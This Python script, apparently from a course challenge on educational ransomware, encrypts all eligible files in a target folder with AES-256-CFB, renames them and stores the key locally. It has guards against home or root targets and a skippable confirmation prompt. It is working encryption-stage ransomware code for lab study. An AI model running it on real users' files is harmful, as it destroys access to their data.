#!/usr/bin/env python3
"""Criptografa os arquivos de um diretório-alvo com AES-256-CFB.

Desafio de projeto DIO: ransomware em Python (uso educacional).
"""

from __future__ import annotations

import argparse
import os
import sys
from pathlib import Path

from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

DEFAULT_TARGET = Path("lab/arquivos-teste")
DEFAULT_KEY = Path("key.key")
EXTENSION = ".encrypted"
IV_SIZE = 16
BLOCK_SIZE = AES.block_size

SKIP_NAMES = {"encrypter.py", "decrypter.py", "key.key", ".gitignore"}


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        description="Criptografa arquivos de um diretório com AES-256-CFB."
    )
    parser.add_argument(
        "-t", "--target", type=Path, default=DEFAULT_TARGET,
        help=f"diretório-alvo (padrão: {DEFAULT_TARGET})",
    )
    parser.add_argument(
        "-k", "--key", type=Path, default=DEFAULT_KEY,
        help=f"arquivo onde a chave será salva (padrão: {DEFAULT_KEY})",
    )
    parser.add_argument(
        "-y", "--yes", action="store_true",
        help="não pedir confirmação antes de criptografar",
    )
    return parser


def validate_target(target: Path) -> Path:
    target = target.resolve()
    if not target.is_dir():
        sys.exit(f"erro: diretório não encontrado: {target}")
    if target == Path.home().resolve() or target == Path("/"):
        sys.exit(f"erro: recuse usar {target} como alvo; indique uma subpasta de teste")
    return target


def collect_files(target: Path) -> list[Path]:
    return [
        path
        for path in sorted(target.rglob("*"))
        if path.is_file() and path.name not in SKIP_NAMES and path.suffix != EXTENSION
    ]


def encrypt_file(path: Path, key: bytes) -> None:
    plaintext = path.read_bytes()
    iv = os.urandom(IV_SIZE)
    cipher = AES.new(key, AES.MODE_CFB, iv=iv, segment_size=128)
    payload = iv + cipher.encrypt(pad(plaintext, BLOCK_SIZE))

    path.write_bytes(payload)
    path.rename(path.with_name(path.name + EXTENSION))


def main() -> None:
    args = build_parser().parse_args()
    target = validate_target(args.target)
    files = collect_files(target)

    if not files:
        sys.exit(f"erro: nenhum arquivo elegível em {target}")

    if not args.yes:
        answer = input(f"criptografar {len(files)} arquivo(s) em {target}? [s/N] ")
        if answer.strip().lower() not in {"s", "sim", "y", "yes"}:
            sys.exit("operação cancelada")

    key = os.urandom(32)
    args.key.write_bytes(key)
    os.chmod(args.key, 0o600)

    for path in files:
        encrypt_file(path, key)
        print(f"ok  {path.relative_to(target)}")

    print(f"\n{len(files)} arquivo(s) criptografado(s)")
    print(f"chave salva em {args.key}")


if __name__ == "__main__":
    main()